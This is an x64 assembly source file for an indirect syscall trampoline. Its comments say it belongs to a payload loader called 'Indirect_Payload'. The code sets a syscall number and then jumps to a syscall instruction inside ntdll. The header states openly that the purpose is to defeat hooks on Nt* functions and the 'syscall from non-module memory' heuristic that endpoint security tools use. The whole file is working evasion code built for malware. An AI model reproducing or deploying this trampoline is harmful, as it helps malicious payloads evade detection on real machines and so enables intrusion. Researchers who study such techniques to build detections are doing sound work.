# ============================================================================
# syscall_trampoline.asm - x64 INDIRECT syscall trampoline (GAS / mingw-w64)
# ----------------------------------------------------------------------------
# Used by Indirect_Payload.
#
# Unlike Direct_Odd_Loader's per-gate stubs, this is ONE shared trampoline.
# The SSN and the address of a `syscall` instruction inside ntdll are kept in
# globals and refreshed by SetSSn() before every call.
#
# WHY THIS WORKS
#   `syscall` takes its index from EAX, not from where the instruction lives.
#   So the trampoline may jump to ANY `0F 05` inside ntdll. The instruction
#   still retires with RIP inside ntdll.dll - which is the entire objective,
#   because it defeats both a prologue hook on Nt* and the "syscall from
#   non-module memory" heuristic.
#
# Trampoline layout:
#   RunSyscall:
#       mov r10, rcx                        ; syscall ABI
#       mov eax, dword ptr [wSystemCall]    ; SSN, set by SetSSn()
#       jmp qword ptr [qSyscallInsAdress]   ; -> ntdll's `syscall`
#       ret                                 ; reached when ntdll's ret returns
#
# No PE section needs to be RWX: the trampoline is plain read-only code in
# .text, and the two pointers live in .data.
# ============================================================================

    .data

    .global wSystemCall
    .global qSyscallInsAdress
    .align 8
wSystemCall:
    .long   0
    .align 8
qSyscallInsAdress:
    .quad   0

    .text

# ---------------------------------------------------------------------------
# VOID SetSSn(IN DWORD dwSsn, IN PVOID pSyscallInstAddress)
#   RCX = ssn, RDX = address of a `syscall` instruction inside ntdll
# ---------------------------------------------------------------------------
    .global SetSSn
SetSSn:
    xor     %eax, %eax                      # clear stale state first
    mov     %rax, qSyscallInsAdress(%rip)
    mov     %eax, wSystemCall(%rip)
    mov     %ecx, %eax                      # eax = ssn
    mov     %eax, wSystemCall(%rip)
    mov     %rdx, qSyscallInsAdress(%rip)   # stash gadget address
    ret

# ---------------------------------------------------------------------------
# RunSyscall - same argument registers as the Nt* prototype being called.
# The caller's `call RunSyscall` pushed a return address; ntdll's `ret`
# returns to it. Exactly ONE ret for ONE call - adding a second ret here
# over-pops the stack.
# ---------------------------------------------------------------------------
    .global RunSyscall
RunSyscall:
    mov     %rcx, %r10                      # r10 = arg1 (syscall ABI)
    mov     wSystemCall(%rip), %eax         # eax = SSN
    jmp     *qSyscallInsAdress(%rip)        # -> ntdll: syscall; ret
    # unreachable
